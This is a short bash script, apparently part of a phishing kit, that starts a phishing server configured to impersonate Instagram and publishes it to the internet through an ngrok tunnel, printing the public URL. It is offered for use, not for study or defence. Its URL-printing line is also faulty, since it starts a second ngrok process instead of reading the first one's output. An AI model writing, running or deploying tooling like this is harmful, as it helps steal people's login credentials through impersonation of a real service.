#!/usr/bin/env bash
# run_phish.sh – starts the server and opens a tunnel automatically

# 1. Start phishing server in background
python3 chocolate_bom.py -p instagram --port 8080 &
SERVER_PID=$!

# 2. Wait a bit for the server to bind
sleep 1

# 3. Start ngrok tunnel
ngrok http 8080 &
NGROK_PID=$!

# 4. Print the public URL (you can parse ngrok output if you want)
echo "✅ Public URL: https://$(ngrok http 8080 | grep -m1 "https://" | awk '{print $2}')"

# 5. Wait until you stop the script
wait $SERVER_PID
kill $NGROK_PID
